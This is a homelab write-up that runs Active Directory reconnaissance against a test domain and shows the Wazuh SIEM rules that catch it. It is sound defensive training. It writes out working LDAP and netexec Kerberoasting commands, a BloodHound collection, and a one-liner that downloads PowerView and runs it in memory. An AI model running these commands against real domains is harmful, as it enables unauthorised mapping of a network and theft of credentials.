# Lab 18 — Active Directory Enumeration & LDAP Reconnaissance (Attack + Wazuh Detection)

## Overview
Before launching credential or delegation attacks (Kerberoasting, Unconstrained/Constrained Delegation, DCSync), an attacker with a compromised low-privilege domain account enumerates Active Directory to map users, SPNs, delegation settings, and high-value groups.

This lab demonstrates realistic AD enumeration from **Kali Linux** (`ldapsearch`, `netexec`, `bloodhound-python`) and **Windows** (`ActiveDirectory` PowerShell module, `net`, `nltest`, `dsquery`, `PowerView`), and detects all activity across **three telemetry layers** in Wazuh SIEM:
- **Directory Service Event ID 1644** (`100136`) — Sensitive LDAP search filters
- **Sysmon Event ID 1** (`100137`) — Native Windows AD recon binaries
- **PowerShell Operational Event ID 4104** (`100139`) — In-memory PowerView script blocks
- **Security Event ID 4769** (`100133`) — Kerberos TGS request during automated SPN enumeration

---

## MITRE ATT&CK Mapping
| Tactic | Technique | ID |
|---|---|---|
| Discovery | Account Discovery: Domain Account | `T1087.002` |
| Discovery | Permission Groups Discovery: Domain Groups | `T1069.002` |
| Discovery | Domain Trust Discovery | `T1482` |
| Credential Access | Steal or Forge Kerberos Tickets: Kerberoasting | `T1558.003` |
| Execution | Command and Scripting Interpreter: PowerShell | `T1059.001` |

---

## Lab Environment
- **Domain Controller:** `WIN-SOCLAB.soclab.local` (`192.168.100.146`)
- **Attacker & Wazuh SIEM:** Kali Linux (`192.168.100.50`, `single-node-wazuh.manager-1`)
- **Compromised Low-Priv Account:** `emp.recon@soclab.local` (member of `Domain Users` only)

---

## Step 1: Target Setup (`WIN-SOCLAB`)

### 1.1 Create Low-Privilege Employee Account
```powershell
New-ADUser -Name "emp.recon" -SamAccountName "emp.recon" -UserPrincipalName "emp.recon@soclab.local" -AccountPassword (ConvertTo-SecureString "Pass123!" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
Get-ADPrincipalGroupMembership emp.recon | Select-Object Name
```
![Create low-priv user emp.recon](screenshots/a.png)

### 1.2 Enable Event 1644 & Verify Sysmon64
```powershell
reg add "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Diagnostics" /v "15 Field Engineering" /t REG_DWORD /d 5 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v "Expensive Search Results Threshold" /t REG_DWORD /d 1 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters" /v "Inefficient Search Results Threshold" /t REG_DWORD /d 1 /f
Get-Service *sysmon*
```
![Enable LDAP logging and verify Sysmon64](screenshots/Screenshot_1.png)

Wazuh immediately detects the off-hours account creation (`100109`):
![Wazuh 100109 alert](screenshots/Screenshot_2.png)
![Wazuh 100109 emp.recon hit](screenshots/Screenshot_3.png)
![Wazuh 100109 document details](screenshots/Screenshot_4.png)

---

## Step 2: Remote AD Enumeration from Kali Linux (`192.168.100.50`)

### 2.1 `ldapsearch` — Users, SPNs, Delegation & AdminSDHolder
```bash
DC_IP="192.168.100.146"
BASE_DN="DC=soclab,DC=local"
USER="emp.recon@soclab.local"
PASS='[REDACTED]'

ldapsearch -x -H ldap://$DC_IP -D "$USER" -w "$PASS" -b "$BASE_DN" "(objectClass=user)" sAMAccountName
ldapsearch -x -H ldap://$DC_IP -D "$USER" -w "$PASS" -b "$BASE_DN" "(servicePrincipalName=*)" sAMAccountName servicePrincipalName
ldapsearch -x -H ldap://$DC_IP -D "$USER" -w "$PASS" -b "$BASE_DN" "(msDS-AllowedToDelegateTo=*)" sAMAccountName msDS-AllowedToDelegateTo
ldapsearch -x -H ldap://$DC_IP -D "$USER" -w "$PASS" -b "$BASE_DN" "(userAccountControl:1.2.840.113556.1.4.803:=524288)" sAMAccountName userAccountControl
ldapsearch -x -H ldap://$DC_IP -D "$USER" -w "$PASS" -b "$BASE_DN" "(adminCount=1)" sAMAccountName adminCount
```
![ldapsearch all users 1](screenshots/Screenshot_5.png)
![ldapsearch all users 2](screenshots/Screenshot_6.png)
![ldapsearch SPN 1](screenshots/Screenshot_7.png)
![ldapsearch SPN 2](screenshots/Screenshot_8.png)
![ldapsearch Constrained Delegation](screenshots/Screenshot_9.png)
![ldapsearch Unconstrained Delegation](screenshots/Screenshot_10.png)
![ldapsearch adminCount=1](screenshots/Screenshot_11.png)

### 2.2 `netexec` — Automated Kerberoasting & Delegation Recon
```bash
netexec ldap 192.168.100.146 -u emp.recon -p '[REDACTED]' --kerberoasting /tmp/kerb.txt
netexec ldap 192.168.100.146 -u emp.recon -p '[REDACTED]' --trusted-for-delegation
```
![netexec kerberoasting and delegation](screenshots/Screenshot_12.png)

### 2.3 `bloodhound-python` — Full AD Graph Collection
```bash
bloodhound-python -u emp.recon -p '[REDACTED]' -d soclab.local -ns 192.168.100.146 -c All
```
![bloodhound-python collection](screenshots/Screenshot_13.png)

---

## Step 3: Windows Enumeration (PowerShell, CMD & PowerView)

### 3.1 PowerShell ActiveDirectory Module
```powershell
Import-Module ActiveDirectory
Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName | Select-Object SamAccountName,ServicePrincipalName
Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties SamAccountName | Select-Object SamAccountName
Get-ADObject -LDAPFilter "(msDS-AllowedToDelegateTo=*)" -Properties msDS-AllowedToDelegateTo,SamAccountName | Select-Object SamAccountName,msDS-AllowedToDelegateTo
Get-ADGroupMember -Identity "Domain Admins" -Recursive | Select-Object Name,SamAccountName
```
![PS AD Module SPN and Unconstrained](screenshots/Screenshot_14.png)
![PS AD Module Constrained and Domain Admins](screenshots/Screenshot_15.png)

### 3.2 Native Windows CLI (`net`, `nltest`, `dsquery`)
```cmd
net group "Domain Admins" /domain
net user /domain
nltest /dclist:%USERDNSDOMAIN%
nltest /domain_trusts
dsquery * -filter "(servicePrincipalName=*)" -attr sAMAccountName servicePrincipalName
dsquery * -filter "(msDS-AllowedToDelegateTo=*)" -attr sAMAccountName msDS-AllowedToDelegateTo
```
![Native net commands](screenshots/Screenshot_16.png)
![Native nltest and dsquery commands](screenshots/Screenshot_17.png)

### 3.3 PowerView (In-Memory PowerShell Recon)
```powershell
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')
Get-NetUser -Domain soclab.local | Select-Object samaccountname,serviceprincipalname
Get-NetComputer -Domain soclab.local | Select-Object samaccountname
Get-DomainTrust -Domain soclab.local
```
![PowerView in-memory recon](screenshots/Screenshot_18.png)

---

## Step 4: Wazuh SIEM Detection Results

### 4.1 Rule `100136` — Sensitive LDAP Search Filter (Event 1644)
![Wazuh 100136 alerts](screenshots/Screenshot_19.png)
![Wazuh 100136 document details 1](screenshots/Screenshot_20.png)
![Wazuh 100136 document details 2](screenshots/Screenshot_21.png)
![Wazuh 100136 document details 3](screenshots/Screenshot_22.png)
![Wazuh 100136 document details 4](screenshots/Screenshot_23.png)

### 4.2 Rule `100133` — Kerberos TGS Request on `svc-deleg` (Event 4769)
![Wazuh 100133 alerts](screenshots/Screenshot_24.png)
![Wazuh 100133 document details 1](screenshots/Screenshot_25.png)
![Wazuh 100133 document details 2](screenshots/Screenshot_26.png)
![Wazuh 100133 document details 3](screenshots/Screenshot_27.png)

### 4.3 Rule `100137` — Native Windows AD Recon CLI (Sysmon Event 1)
![Wazuh 100137 alerts 1](screenshots/Screenshot_28.png)
![Wazuh 100137 alerts 2](screenshots/Screenshot_29.png)
![Wazuh 100137 dsquery document details](screenshots/Screenshot_30.png)

### 4.4 Rule `100139` — PowerView ScriptBlock Execution (Event 4104)
![Wazuh 100139 alerts 1](screenshots/Screenshot_31.png)
![Wazuh 100139 alerts 2](screenshots/Screenshot_32.png)
![Wazuh 100139 document details 1](screenshots/Screenshot_33.png)
![Wazuh 100139 document details 2](screenshots/Screenshot_34.png)

---

## Step 5: Cleanup
```powershell
reg add "HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Diagnostics" /v "15 Field Engineering" /t REG_DWORD /d 0 /f
```
